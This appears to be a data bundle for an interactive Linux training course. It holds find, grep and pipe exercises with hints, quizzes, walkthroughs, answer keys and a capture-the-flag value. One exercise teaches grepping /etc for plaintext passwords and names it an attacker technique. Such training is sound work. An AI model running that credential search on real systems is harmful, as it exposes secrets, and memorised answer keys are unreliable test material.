include the name."},{k:"cmd",re:"^rm .*\\*\\.tmp",fl:"",html:"That misses the one in the folder below. Let <code>find</code> do it."}],hints:["First make a list of exactly the files you want to delete. Nothing more.","<code>find scratch -name &#39;*.tmp&#39;</code> shows three files. If the list is right, add one word at the end.","<code>find scratch -name &#39;*.tmp&#39; -delete</code>. keep.txt stays, because its name does not match."],learnHtml:"<code>find</code> can also act on what it finds. Always run it without the action first and read the list. Then add <code>-delete</code> at the end.",answer:{cmds:["find scratch -name '*.tmp' -delete"]},titleHtml:"Delete every <code>.tmp</code> file under <code>scratch</code>, and nothing else, with one <code>find</code> command"},{id:"which",title:"Find out which file runs when you type `python3`",type:"simulated_state",condition:"typed(/^(which|whereis|type|command -v) .*python3/)",see:{t:"Other finders",id:"s-other-finders"},near:[],hints:["The question in one word: &quot;which?&quot;","<code>which</code> and the name of the command. <code>type</code> and <code>whereis</code> work too.","Type <code>which python3</code>. It answers /usr/bin/python3."],learnHtml:"When you type a name, the shell searches a list of folders and runs the first match. <code>which</code> tells you which one it picked. It is useful when two versions are installed.",answer:{cmds:["which python3"]},titleHtml:"Find out which file runs when you type <code>python3</code>"},{id:"g1",title:"How many lines in `/var/log/syslog` contain `error`, in any mix of capitals?",type:"answer_submitted",prompt:"Lines",accept:["43"],see:{t:"grep",id:"s-grep"},near:[{k:"cmd",re:"^grep error \\/var\\/log\\/syslog",fl:"",html:"Capitals matter by default, and this log says ERROR. Add <code>-i</code>."},{k:"prog",name:"grep"}],hints:["<code>grep</code> can count for you, and it can ignore capital letters.","<code>-c</code> counts and <code>-i</code> ignores case. You can join them.","<code>grep -ic error /var/log/syslog</code> prints <strong>43</strong>."],learnHtml:"<code>grep</code> prints the lines that contain a word: <code>grep word file</code>. Add <code>-i</code> to ignore capitals and <code>-c</code> to get only the number.",answer:{v:"43"},titleHtml:"How many lines in <code>/var/log/syslog</code> contain <code>error</code>, in any mix of capitals?"},{id:"g2",title:"A password is written in a file under `/etc`. Which file?",type:"answer_submitted",prompt:"Path",accept:["/etc/harbour-sync/sync.conf","sync.conf"],see:{t:"grep",id:"s-grep"},near:[{k:"cmd",re:"^grep -\\w*r\\w* password \\/etc",fl:"",html:"The word is written in capitals. Add <code>-i</code>."}],hints:["Search inside all files of /etc for the word &quot;password&quot;.","<code>-r</code> goes through all folders, and <code>-i</code> also finds PASSWORD. Hide the errors with <code>2&gt;/dev/null</code>.","<code>grep -ri password /etc 2&gt;/dev/null</code>. Most lines are settings, but in <strong>/etc/harbour-sync/sync.conf</strong> there is a real password."],learnHtml:"With <code>-r</code>, <code>grep</code> searches every file below a folder and prints the name in front of each match. Attackers run exactly this after getting in.",answer:{v:"/etc/harbour-sync/sync.conf"},titleHtml:"A password is written in a file under <code>/etc</code>. Which file?"},{id:"g3",title:"Show `/etc/ssh/sshd_config` without comments and empty lines",type:"simulated_state",condition:"typed(/^e?grep .*-\\w*v.*sshd_config/)",see:{t:"Patterns",id:"s-patterns"},near:[{k:"cmd",re:"^cat .*sshd_config",fl:"",html:"Now let <code>grep</code> remove the noise. Start with <code>grep -v &#39;^#&#39; /etc/ssh/sshd_config</code>."}],hints:["You want everything except two kinds of lines. Which option turns a search around?","It is <code>-v</code>. A comment starts with #, so the pattern is <code>^#</code>. An empty line has nothing between start and end: <code>^$</code>.","<code>grep -vE &#39;^#|^$&#39; /etc/ssh/sshd_config</code>. Now you see only the settings that count."],learnHtml:"<code>-v</code> turns the search around, so it shows lines that do <strong>not</strong> match. <code>^</code> is the start of a line and <code>$</code> the end. With <code>-E</code> you can give two patterns, separated by <code>|</code>.",answer:{cmds:["grep -vE '^#|^$' /etc/ssh/sshd_config"]},titleHtml:"Show <code>/etc/ssh/sshd_config</code> without comments and empty lines"},{id:"g4",title:"Print a line of the log together with the lines around it",type:"simulated_state",condition:"typed(/grep .*-[ABC] ?\\d/)",see:{t:"grep",id:"s-grep"},near:[{k:"cmd",re:"^grep -[abc] ?\\d",fl:"",html:"Those letters have to be capitals here."}],hints:["Search syslog for ERROR, and ask for some lines around each match.","<code>-C</code> and a number shows that many lines before and after.","<code>grep -C 2 ERROR /var/log/syslog</code>"],learnHtml:"One line seldom tells the whole story. <code>-A</code> shows lines after the match, <code>-B</code> before it, and <code>-C</code> on both sides.",answer:{cmds:["grep -C 2 ERROR /var/log/syslog"]},titleHtml:"Print a line of the log together with the lines around it"},{id:"flag",title:"One file under `/opt` holds a flag. Find it",type:"flag_submitted",flag_id:"flag-1",see:{t:"grep",id:"s-grep"},near:[{k:"cmd",re:"^find \\/opt .*flag",fl:"i",html:"<code>find</code> looks at names. The flag is inside a file, so use <code>grep -r</code>."}],hints:["The flag is inside a file, so search by content, not by name.","Every flag starts with SHELLSCHOOL. Search all of /opt for it.","<code>grep -r SHELLSCHOOL /opt</code> prints the file and the line. Copy from S to the closing bracket."],learnHtml:"You know what the text looks like, but not where it is. All flags start with the same word, so search for that.",answer:{v:"SHELLSCHOOL{grep_finds_it_all}"},titleHtml:"One file under <code>/opt</code> holds a flag. Find it"}],flags:[{id:"flag-1",value:"SHELLSCHOOL{grep_finds_it_all}",points:100,awarded_for:"Searching a folder tree by content"}],quiz:[{id:"q1",prompt:"What is the difference between `find` and `grep`?",options:["`find` is newer","`find` searches for files and `grep` searches inside them","`grep` is only for logs","None"],correct:1,explanation:"Together they are powerful: `find` picks the files and `grep` reads them.",promptHtml:"What is the difference between <code>find</code> and <code>grep</code>?",optionsHtml:["<code>find</code> is newer","<code>find</code> searches for files and <code>grep</code> searches inside them","<code>grep</code> is only for logs","None"],explHtml:"Together they are powerful: <code>find</code> picks the files and <code>grep</code> reads them."},{id:"q2",prompt:"`locate` is much faster than `find`. What is the catch?",options:["It deletes files","It costs money","It only works as root","It reads a list made earlier so new files may be missing"],correct:3,explanation:"`updatedb` refreshes the list, usually once a day.",promptHtml:"<code>locate</code> is much faster than <code>find</code>. What is the catch?",optionsHtml:["It deletes files","It costs money","It only works as root","It reads a list made earlier so new files may be missing"],explHtml:"<code>updatedb</code> refreshes the list, usually once a day."},{id:"q3",prompt:"What does `2>/dev/null` do?",options:["Throws error messages away and keeps the normal output","Hides everything","Deletes errors from the disk","Runs the command twice"],correct:0,explanation:"`/dev/null` swallows whatever you send it.",promptHtml:"What does <code>2&gt;/dev/null</code> do?",optionsHtml:["Throws error messages away and keeps the normal output","Hides everything","Deletes errors from the disk","Runs the command twice"],explHtml:"<code>/dev/null</code> swallows whatever you send it."},{id:"q4",prompt:"A program keeps its password in a plain text file. What should happen?",options:["Restrict who can read it, and better, move it to a secrets manager","Nothing. It is in /etc","Rename the file","Hide it with a dot"],correct:0,explanation:"Searching for passwords in files is one of the first things an attacker does after getting in.",promptHtml:"A program keeps its password in a plain text file. What should happen?",optionsHtml:["Restrict who can read it, and better, move it to a secrets manager","Nothing. It is in /etc","Rename the file","Hide it with a dot"],explHtml:"Searching for passwords in files is one of the first things an attacker does after getting in."}],groups:[{title:"Find by property",checks:["name","conf","size","new","own","exec","which"]},{title:"Search inside files",checks:["g1","g2","g3","g4","flag"]}],walk:`<ol>
<li><code>find / -name lost-manifest.txt 2&gt;/dev/null</code></li>
<li><code>find /etc -name &#39;*.conf&#39; -type f 2&gt;/dev/null | wc -l</code>: 3</li>
<li><code>find /var/log -size +100k</code>: access.log</li>
<li><code>find /etc -type f -mtime -1 2&gt;/dev/null</code>: night-job</li>
<li><code>find /srv/share -user marcus</code>: draft-budget.txt</li>
<li><code>find scratch -name &#39;*.tmp&#39; -delete</code></li>
<li><code>which python3</code></li>
<li><code>grep -ic error /var/log/syslog</code>: 43</li>
<li><code>grep -ri password /etc 2&gt;/dev/null</code>: sync.conf</li>
<li><code>grep -vE &#39;^#|^$&#39; /etc/ssh/sshd_config</code></li>
<li><code>grep -C 2 ERROR /var/log/syslog</code></li>
<li><code>grep -r SHELLSCHOOL /opt</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to find a file when you only know something about it</li>
<li>How to search inside thousands of files at once</li>
<li>Enough patterns to be useful today</li>
</ul>
<h2 id="s-find"><code>find</code></h2>
<p><code>find where conditions action</code></p>
<div class="md-t"><table>
<thead>
<tr>
<th>Condition</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>-name &#39;*.log&#39;</code></td>
<td>The name. <code>-iname</code> ignores capitals</td>
</tr>
<tr>
<td><code>-type f</code>, <code>-type d</code></td>
<td>Files, folders</td>
</tr>
<tr>
<td><code>-size +100k</code></td>
<td>Larger than 100 KB. <code>-</code> is smaller</td>
</tr>
<tr>
<td><code>-mtime -1</code></td>
<td>Changed less than a day ago. <code>-mmin -30</code>: 30 minutes</td>
</tr>
<tr>
<td><code>-user marcus</code></td>
<td>The owner. Also <code>-group</code></td>
</tr>
<tr>
<td><code>-perm -4000</code></td>
<td>Permission bits, here setuid</td>
</tr>
<tr>
<td><code>-empty</code></td>
<td>Nothing inside</td>
</tr>
<tr>
<td><code>-maxdepth 2</code></td>
<td>Do not go deeper</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Action</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td>(nothing)</td>
<td>Prints the path</td>
</tr>
<tr>
<td><code>-exec cmd {} \\;</code></td>
<td>Runs a command on each match</td>
</tr>
<tr>
<td><code>-exec cmd {} +</code></td>
<td>Runs it once with all matches</td>
</tr>
<tr>
<td><code>-delete</code></td>
<td>Removes. Always print first</td>
</tr>
</tbody></table></div>
<h2 id="s-other-finders">Other finders</h2>
<ul>
<li><code>locate name</code> looks in a list that is refreshed once a day. Very fast. <code>updatedb</code> refreshes it now.</li>
<li><code>which cmd</code> shows the program that would run. <code>whereis</code> adds the manual.</li>
</ul>
<h2 id="s-grep"><code>grep</code></h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>-i</code></td>
<td>Ignore capitals</td>
</tr>
<tr>
<td><code>-n</code></td>
<td>Show line numbers</td>
</tr>
<tr>
<td><code>-c</code></td>
<td>Count matching lines</td>
</tr>
<tr>
<td><code>-v</code></td>
<td>Show lines that do <strong>not</strong> match</td>
</tr>
<tr>
<td><code>-r</code></td>
<td>Search folders</td>
</tr>
<tr>
<td><code>-l</code></td>
<td>Only file names</td>
</tr>
<tr>
<td><code>-w</code></td>
<td>Whole words</td>
</tr>
<tr>
<td><code>-o</code></td>
<td>Only the matching part</td>
</tr>
<tr>
<td><code>-E</code></td>
<td>Extended patterns</td>
</tr>
<tr>
<td><code>-A</code>, <code>-B</code>, <code>-C</code></td>
<td>Lines after, before, around</td>
</tr>
</tbody></table></div>
<h2 id="s-patterns">Patterns</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Matches</th>
</tr>
</thead>
<tbody><tr>
<td><code>^</code> and <code>$</code></td>
<td>Start and end of the line</td>
</tr>
<tr>
<td><code>.</code></td>
<td>Any one character</td>
</tr>
<tr>
<td><code>*</code></td>
<td>The thing before it, zero or more times</td>
</tr>
<tr>
<td><code>+</code>, <code>?</code></td>
<td>One or more, zero or one (with <code>-E</code>)</td>
</tr>
<tr>
<td><code>[0-9]</code></td>
<td>One from a set</td>
</tr>
<tr>
<td><code>{1,3}</code></td>
<td>Between one and three times (with <code>-E</code>)</td>
</tr>
<tr>
<td><code>a&#124;b</code></td>
<td>a or b (with <code>-E</code>)</td>
</tr>
</tbody></table></div>
<p>These are <strong>regular expressions</strong>. They look like shell wildcards and are not: <code>*</code> means something different.</p>
<p>An IP address, roughly: <code>grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39;</code></p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/grep/manual/grep.html" target="_blank" rel="noopener noreferrer">GNU grep manual</a></li>
<li><a href="https://attack.mitre.org/techniques/T1552/001/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1552.001: Credentials In Files</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"waldo",title:"You were looking for him too",story:"He is not on this server. In 2015 a data scientist worked out the fastest way to search the picture books, by mapping where he hid in all of them. Searching well is a science.",clue:"Look for a man in a striped shirt.",when:"tried(/\\b(find|grep|locate|which|whereis)\\b.*(waldo|wally)/i)",link:["Who is he?","https://en.wikipedia.org/wiki/Where's_Wally%3F"],clueHtml:"Look for a man in a striped shirt."},{id:"grepname",title:"What does grep mean?",story:"In the old editor ed, you typed g/re/p to say: globally, find this regular expression, and print it. Ken Thompson turned that into its own program, and kept the name.",clue:"Read the manual of this lab's most famous command.",when:"man(grep)",link:["More about grep","https://en.wikipedia.org/wiki/Grep"],clueHtml:"Read the manual of this lab&#39;s most famous command."}]},{schema_version:1,id:"07-pipes-and-redirection",title:"Pipes and redirection",summary:"Join small commands into tools nobody has written yet, and decide where every byte goes.",track:"core",difficulty:"beginner",estimated_minutes:20,tags:["linux","pipes","streams","xargs"],objectives:["Explain the three standard streams","Send output and errors where you want","Build pipelines"],standards:{mitre_attack:["T1059.004","T1074.001"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","guide"],open:["terminal"],files:[{path:"/home/learner/hosts.txt",content:`web01
files01
backup01
web01
api
files01
web01
`},{path:"/home/learner/old-reports.txt",content:`reports/jan.txt
reports/feb.txt
reports/mar.txt
`},{path:"/home/learner/reports/jan.txt",content:`january
`},{path:"/home/learner/reports/feb.txt",content:`february
`},{path:"/home/learner/reports/mar.txt",content:`march
`},{path:"/home/learner/reports/nov.txt",content:`november, keep
`}]},checks:[{id:"out",title:"Save the date in a file called `log.txt`",type:"simulated_state",condition:"typed(/^date\\s*>\\s*(~\\/)?log\\.txt/) && exists(/home/learner/log.txt)",see:{t:"Redirection",id:"s-redirection"},near:[{k:"cmd",re:"^echo date\\s*>",fl:"",html:"That saves the word &quot;date&quot;. Leave out <code>echo</code>, so that the command itself runs."},{k:"cmd",re:"^date$",fl:"",html:"That prints it on the screen. Add <code>&gt; log.txt</code>."}],hints:["Run <code>date</code> first and look at the output. Then send the same thing to a file.","The arrow <code>&gt;</code> points from the command to the file.","Type <code>date &gt; log.txt</code>. Check it with <code>cat log.txt</code>."],learnHtml:"Normally a command prints to the screen. <code>&gt;</code> sends that text into a file instead. Nothing appears on the screen, and that is correct. For example, <code>ls &gt; list.txt</code>.",answer:{cmds:["date > log.txt"]},titleHtml:"Save the date in a file called <code>log.txt</code>"},{id:"app",title:"Add the output of `uptime` below it",type:"simulated_state",condition:"has(/home/learner/log.txt, /2026[\\s\\S]*load average/)",see:{t:"Redirection",id:"s-redirection"},near:[{k:"cmd",re:"^uptime\\s*>\\s*(~\\/)?log",fl:"",html:"One arrow replaced the whole file, so the date is gone. Save the date again, then use two arrows."}],hints:["One arrow would erase the date. How do you add something instead?","Use two arrows.","Type <code>uptime &gt;&gt; log.txt</code>, then <code>cat log.txt</code>. You should see two lines."],learnHtml:"A single <code>&gt;</code> always starts the file again from empty. Two of them, <code>&gt;&gt;</code>, add to the end. Mixing them up is a classic way to lose a file.",answer:{cmds:["uptime >> log.txt"]},titleHtml:"Add the output of <code>uptime</code> below it"},{id:"in",title:"Feed `hosts.txt` into `sort` with `<`",type:"simulated_state",condition:"typed(/sort.*<\\s*(~\\/)?hosts\\.txt/)",see:{t:"Redirection",id:"s-redirection"},near:[{k:"cmd",re:"^sort hosts\\.txt",fl:"",html:"Same result, because <code>sort</code> can open files itself. Try it with <code>&lt;</code> this time."}],hints:["The arrow points the other way, from the file to the command.","<code>sort &lt; file</code>","Type <code>sort &lt; hosts.txt</code>"],learnHtml:"<code>&lt;</code> works in the other direction. The program reads the file as if you had typed it.",answer:{cmds:["sort < hosts.txt"]},titleHtml:"Feed <code>hosts.txt</code> into <code>sort</code> with <code>&lt;</code>"},{id:"err",title:"Search `/etc` with `find` and throw only the error messages away",type:"simulated_state",condition:"tried(/^find \\/.*2>\\s*\\/dev\\/null/)",see:{t:"Three streams",id:"s-three-streams"},near:[{k:"cmd",re:"^find .*[^2]>\\s*\\/dev\\/null",fl:"",html:"That threw away the results and kept the errors. Put a 2 in front of the arrow."},{k:"prog",name:"find"}],hints:["Run <code>find /etc -name &#39;*.conf&#39;</code> first, and look at the errors in between.","Errors travel on channel 2. Send only that channel to the bin, /dev/null.","Type <code>find /etc -name &#39;*.conf&#39; 2&gt;/dev/null</code>. No space between the 2 and the arrow."],learnHtml:"Results and errors both appear on your screen, but they travel on different channels: 1 for results and 2 for errors. So you can throw away just one of them. <code>/dev/null</code> is a bin that never fills up.",answer:{cmds:["find /etc -name '*.conf' 2>/dev/null"]},titleHtml:"Search <code>/etc</code> with <code>find</code> and throw only the error messages away"},{id:"both",title:"Save the output and the errors of `ls /etc /nope` in `both.txt`",type:"simulated_state",condition:"has(/home/learner/both.txt, /passwd/) && has(/home/learner/both.txt, /cannot access/)",see:{t:"Redirection",id:"s-redirection"},near:[{k:"cmd",re:"2>&1.*>\\s*both",fl:"",html:"The order matters. First <code>&gt; both.txt</code>, and after that <code>2&gt;&amp;1</code>."},{k:"cmd",re:"^ls \\/etc \\/nope\\s*>\\s*both\\.txt$",fl:"",html:"The errors still went to the screen. Add <code>2&gt;&amp;1</code> at the end."}],hints:["First send the normal output to the file. Then add something for the errors.","<code>2&gt;&amp;1</code> means &quot;send channel 2 to where channel 1 goes now&quot;. So it has to come after the file.","Type <code>ls /etc /nope &gt; both.txt 2&gt;&amp;1</code>, then <code>cat both.txt</code>."],learnHtml:"To put both in one file, send the output there first, then say that 2 should go to the same place as 1: <code>2&gt;&amp;1</code>. The order matters.",answer:{cmds:["ls /etc /nope > both.txt 2>&1"]},titleHtml:"Save the output and the errors of <code>ls /etc /nope</code> in <code>both.txt</code>"},{id:"pipe",title:"How many lines does `ls /etc` print? Let another command count them",type:"answer_submitted",prompt:"Lines",accept:["27"],see:{t:"Pipes",id:"s-pipes"},near:[{k:"ans",v:"28",html:"One too many. Does your list include an extra line, like the total from <code>ls -l</code>?"}],hints:["Which command counts lines? You used it in lab 4.","Put the pipe <code>|</code> between the two commands.","<code>ls /etc | wc -l</code> prints <strong>27</strong>."],learnHtml:"The <strong>pipe</strong> <code>|</code> sends the output of one command straight into the next. Small tools become big ones this way. You know a command that counts lines.",answer:{v:"27"},titleHtml:"How many lines does <code>ls /etc</code> print? Let another command count them"},{id:"uniq",title:"Which host appears most often in `hosts.txt`? Count with a pipeline",detail:"`sort | uniq -c | sort -rn` is the most useful pipeline there is.",type:"answer_submitted",prompt:"Host",accept:["web01"],see:{t:"Pipes",id:"s-pipes"},near:[{k:"cmd",re:"^uniq ",fl:"",html:"<code>uniq</code> only sees repeats that are next to each other. Sort the file first."},{k:"cmd",re:"^sort hosts\\.txt \\| uniq -c$",fl:"",html:"Nearly there. Add <code>| sort -rn</code> to put the largest first."}],hints:["Think in steps: bring equal names together, count them, put the largest first.","<code>sort</code> brings them together, <code>uniq -c</code> counts, and <code>sort -rn</code> sorts by number, largest first.","<code>sort hosts.txt | uniq -c | sort -rn</code>. The first line says 3 <strong>web01</strong>."],learnHtml:"<code>uniq -c</code> counts repeated lines, but only when they are next to each other. So <code>sort</code> comes first. A second <code>sort -rn</code> puts the largest number at the top.",answer:{v:"web01"},titleHtml:"Which host appears most often in <code>hosts.txt</code>? Count with a pipeline",detailHtml:"<code>sort | uniq -c | sort -rn</code> is the most useful pipeline there is."},{id:"tee",title:"See the sorted list and save it to `sorted.txt` at the same time",type:"simulated_state",condition:"typed(/\\|\\s*tee /) && has(/home/learner/sorted.txt, /^api\\nbackup01/)",see:{t:"Helpers",id:"s-helpers"},near:[{k:"cmd",re:"^sort hosts\\.txt\\s*>\\s*sorted",fl:"",html:"That saves it, but you see nothing. Use <code>| tee sorted.txt</code> instead."},{k:"cmd",re:"^(cat )?hosts.*tee",fl:"",html:"The list has to be sorted first: <code>sort hosts.txt | tee sorted.txt</code>."}],hints:["Sort the list, then send it through <code>tee</code>.","<code>tee</code> needs the name of the file. It comes after a pipe, not after an arrow.","Type <code>sort hosts.txt | tee sorted.txt</code>"],learnHtml:"<code>tee</code> is named after the T-shaped pipe that plumbers use. What flows through goes to the screen and into a file at the same time.",answer:{cmds:["sort hosts.txt | tee sorted.txt"]},titleHtml:"See the sorted list and save it to <code>sorted.txt</code> at the same time"},{id:"and",title:"Make a folder `out` and go into it, but only if making it worked",type:"simulated_state",condition:"typed(/^mkdir \\S*out\\/?\\s*&&\\s*cd /)",see:{t:"Joining commands",id:"s-joining-commands"},near:[{k:"cmd",re:"^mkdir out;",fl:"",html:"With <code>;</code> the second command always runs. Use <code>&amp;&amp;</code>."},{k:"cmd",re:"^mkdir out$",fl:"",html:"Do both in one line. Remove the folder with <code>rmdir out</code>, then try <code>mkdir out &amp;&amp; cd out</code>."}],hints:["Two commands on one line, joined by something that means &quot;only if that worked&quot;.","It is <code>&amp;&amp;</code>, with a space on each side.","Type <code>mkdir out &amp;&amp; cd out</code>. If the folder exists already, remove it first with <code>rmdir out</code>."],learnHtml:"<code>&amp;&amp;</code> runs the second command only if the first one worked. That prevents nasty surprises, such as deleting files in the wrong folder.",answer:{cmds:["mkdir out && cd out"]},titleHtml:"Make a folder <code>out</code> and go into it, but only if making it worked"},{id:"sub",title:"Print a sentence that contains the output of `whoami`",type:"simulated_state",condition:"typed(/^echo .*\\$\\(whoami\\)/)",see:{t:"Helpers",id:"s-helpers"},near:[{k:"cmd",re:"^echo '.*\\$\\(",fl:"",html:"Single quotes keep everything exactly as typed. Use double quotes."},{k:"cmd",re:"^echo .*whoami",fl:"",html:"That prints the word itself. Put it inside <code>$( )</code>."}],hints:["Start with <code>echo</code> and a sentence in double quotes.","Where the name should appear, write <code>$(whoami)</code>.","Type <code>echo &quot;I am $(whoami)&quot;</code>"],learnHtml:"<code>$(command)</code> is replaced by whatever that command prints. For example, <code>echo &quot;Today is $(date)&quot;</code>. Use double quotes, because single quotes switch it off.",answer:{cmds:['echo "I am $(whoami)"']},titleHtml:"Print a sentence that contains the output of <code>whoami</code>"},{id:"xargs",title:"`old-reports.txt` lists files to delete. Delete them all with `xargs`",detail:"Go home first with `cd`.",type:"simulated_state",condition:"typed(/xargs.*\\brm\\b/) && gone(/home/learner/reports/jan.txt) && gone(/home/learner/reports/mar.txt) && exists(/home/learner/reports/nov.txt)",see:{t:"Helpers",id:"s-helpers"},near:[{k:"cmd",re:"^cat old-reports\\.txt \\| rm",fl:"",html:"<code>rm</code> does not listen to the pipe. Put <code>xargs</code> in front of it."},{k:"cmd",re:"xargs echo",fl:"",html:"Good habit. The list looks right, so now use <code>rm</code>."},{k:"cmd",re:"^rm (-r )?reports",fl:"",html:"That also touches the report you want to keep. Use only the names in the list."}],hints:["Go home with <code>cd</code>. Look at the list with <code>cat old-reports.txt</code>.","Send the list through a pipe to <code>xargs</code>, followed by the command that should run. Test it with <code>xargs echo</code>.","Type <code>cat old-reports.txt | xargs rm</code>. nov.txt stays, because it is not in the list."],learnHtml:"<code>rm</code> does not read a list from a pipe. <code>xargs</code> helps: it takes the lines and puts them behind the command as arguments. Try it with <code>echo</code> first to see what would run.",answer:{cmds:["cd","cat old-reports.txt | xargs rm"]},titleHtml:"<code>old-reports.txt</code> lists files to delete. Delete them all with <code>xargs</code>",detailHtml:"Go home first with <code>cd</code>."}],flags:[],quiz:[{id:"q1",prompt:"What is wrong with `sort names.txt > names.txt`?",options:["sort cannot write files","Nothing","It sorts twice","The shell empties the file before sort can read it"],correct:3,explanation:"Write to another name, or use `sort -o names.txt names.txt`.",promptHtml:"What is wrong with <code>sort names.txt &gt; names.txt</code>?",optionsHtml:["sort cannot write files","Nothing","It sorts twice","The shell empties the file before sort can read it"],explHtml:"Write to another name, or use <code>sort -o names.txt names.txt</code>."},{id:"q2",prompt:"Which stream carries error messages?",options:["2","0","1","3"],correct:0,explanation:"0 is input, 1 is normal output and 2 is errors.",promptHtml:"Which stream carries error messages?",optionsHtml:["2","0","1","3"],explHtml:"0 is input, 1 is normal output and 2 is errors."},{id:"q3",prompt:"Why does `uniq` need `sort` in front of it?",options:["It needs numbers","It only removes repeats that are next to each other","It is slow","It does not"],correct:1,explanation:"Sorting brings equal lines together.",promptHtml:"Why does <code>uniq</code> need <code>sort</code> in front of it?",optionsHtml:["It needs numbers","It only removes repeats that are next to each other","It is slow","It does not"],explHtml:"Sorting brings equal lines together."},{id:"q4",prompt:"What does `make || echo failed` do?",options:["Prints failed only if make did not work","Runs both","Runs echo first","Pipes make into echo"],correct:0,explanation:"`&&` continues on success and `||` on failure.",promptHtml:"What does <code>make || echo failed</code> do?",optionsHtml:["Prints failed only if make did not work","Runs both","Runs echo first","Pipes make into echo"],explHtml:"<code>&amp;&amp;</code> continues on success and <code>||</code> on failure."}],groups:[{title:"Send output to files",checks:["out","app","in"]},{title:"Errors travel separately",checks:["err","both"]},{title:"Connect commands",checks:["pipe","uniq","tee"]},{title:"Join them",checks:["and","sub","xargs"]}],walk:`<ol>
<li><code>date &gt; log.txt</code>, then <code>uptime &gt;&gt; log.txt</code></li>
<li><code>sort &lt; hosts.txt</code></li>
<li><code>find /etc -name &#39;*.conf&#39; 2&gt;/dev/null</code></li>
<li><code>ls /etc /nope &gt; both.txt 2&gt;&amp;1</code></li>
<li><code>ls /etc | wc -l</code></li>
<li><code>sort hosts.txt | uniq -c | sort -rn</code>: web01, three times.</li>
<li><code>sort hosts.txt | tee sorted.txt</code></li>
<li><code>mkdir out &amp;&amp; cd out</code>, then <code>cd</code></li>
<li><code>echo &quot;I am $(whoami)&quot;</code></li>
<li><code>cat old-reports.txt | xargs rm</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Where output goes, and how to change that</li>
<li>How to connect commands like building blocks</li>
<li>The pipeline analysts type every day</li>
</ul>
<h2 id="s-three-streams">Three streams</h2>
<p>Every program starts with three open channels:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Number</th>
<th>Name</th>
<th>Usually</th>
</tr>
</thead>
<tbody><tr>
<td>0</td>
<td>Standard input</td>
<td>Your keyboard</td>
</tr>
<tr>
<td>1</td>
<td>Standard output</td>
<td>Your screen</td>
</tr>
<tr>
<td>2</td>
<td>Standard error</td>
<td>Your screen, too</td>
</tr>
</tbody></table></div>
<p>Output and errors look mixed on the screen, but they are separate, so you can send them to different places.</p>
<h2 id="s-redirection">Redirection</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>&gt; file</code></td>
<td>Output into a file, replacing it</td>
</tr>
<tr>
<td><code>&gt;&gt; file</code></td>
<td>Output added to the end</td>
</tr>
<tr>
<td><code>&lt; file</code></td>
<td>Input from a file</td>
</tr>
<tr>
<td><code>2&gt; file</code></td>
<td>Errors into a file</td>
</tr>
<tr>
<td><code>2&gt;/dev/null</code></td>
<td>Throw errors away</td>
</tr>
<tr>
<td><code>&gt; file 2&gt;&amp;1</code></td>
<td>Output and errors into the same file</td>
</tr>
<tr>
<td><code>&lt;&lt;END</code></td>
<td>Input typed right here, until a line that says END</td>
</tr>
</tbody></table></div>
<h2 id="s-pipes">Pipes</h2>
<p><code>a | b</code> connects the output of <code>a</code> to the input of <code>b</code>. No file in between, and both run at the same time.</p>
<p>Unix commands are small on purpose. Each does one thing. The pipe turns them into whatever you need:</p>
<p><code>grep Failed auth.log | awk &#39;{print $11}&#39; | sort | uniq -c | sort -rn | head</code></p>
<p>Read it left to right: keep the failures, take the address, group equal ones, count, largest first, top ten.</p>
<h2 id="s-helpers">Helpers</h2>
<ul>
<li><code>tee file</code> saves a copy and passes everything on. With sudo: <code>echo x | sudo tee /etc/file</code>.</li>
<li><code>xargs cmd</code> turns input lines into arguments. <code>xargs -n 1</code> runs one at a time.</li>
<li><code>$(cmd)</code> puts the output of a command inside another command.</li>
</ul>
<h2 id="s-joining-commands">Joining commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Second command runs</th>
</tr>
</thead>
<tbody><tr>
<td><code>a ; b</code></td>
<td>Always</td>
</tr>
<tr>
<td><code>a &amp;&amp; b</code></td>
<td>Only if a worked</td>
</tr>
<tr>
<td><code>a || b</code></td>
<td>Only if a failed</td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/bash/manual/html_node/Redirections.html" target="_blank" rel="noopener noreferrer">Bash manual: Redirections</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"gardenhose",title:"Like a garden hose",story:"Four pipes in one line! In 1964 Doug McIlroy wrote that programs should screw together like pieces of garden hose. Nine years later Unix got the pipe, and you have just used it exactly as he imagined.",clue:"Join five commands in a single line.",when:"typed(/[^|]\\|[^|]+\\|[^|]+\\|[^|]+\\|[^|]/)",link:["The history of pipes","https://en.wikipedia.org/wiki/Pipeline_(Unix)"],clueHtml:"Join five commands in a single line."},{id:"yesman",title:"The fastest yes in the world",story:"`yes` prints one letter forever, but people have tuned it for years. On a good computer, the GNU version can print several gigabytes of y every second. Nobody needs that. Everybody loves it.",clue:"Agree with everything, but only the first few times.",when:"typed(/^yes\\b.*\\|/)",link:["About yes","https://en.wikipedia.org/wiki/Yes_(Unix)"],clueHtml:"Agree with everything, but only the first few times."}]},{schema_version:1,id:"08-text-tools",title:"Cut, sort, sed and awk",summary:"Turn raw logs and spreadsheets into answers, without opening a spreadsheet.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","awk","sed","logs","checksums"],objectives:["Pull columns out of text","Summarise a log in one line","Verify a file with a checksum"],standards:{mitre_attack:["T1110","T1132.001"],nist:["SP 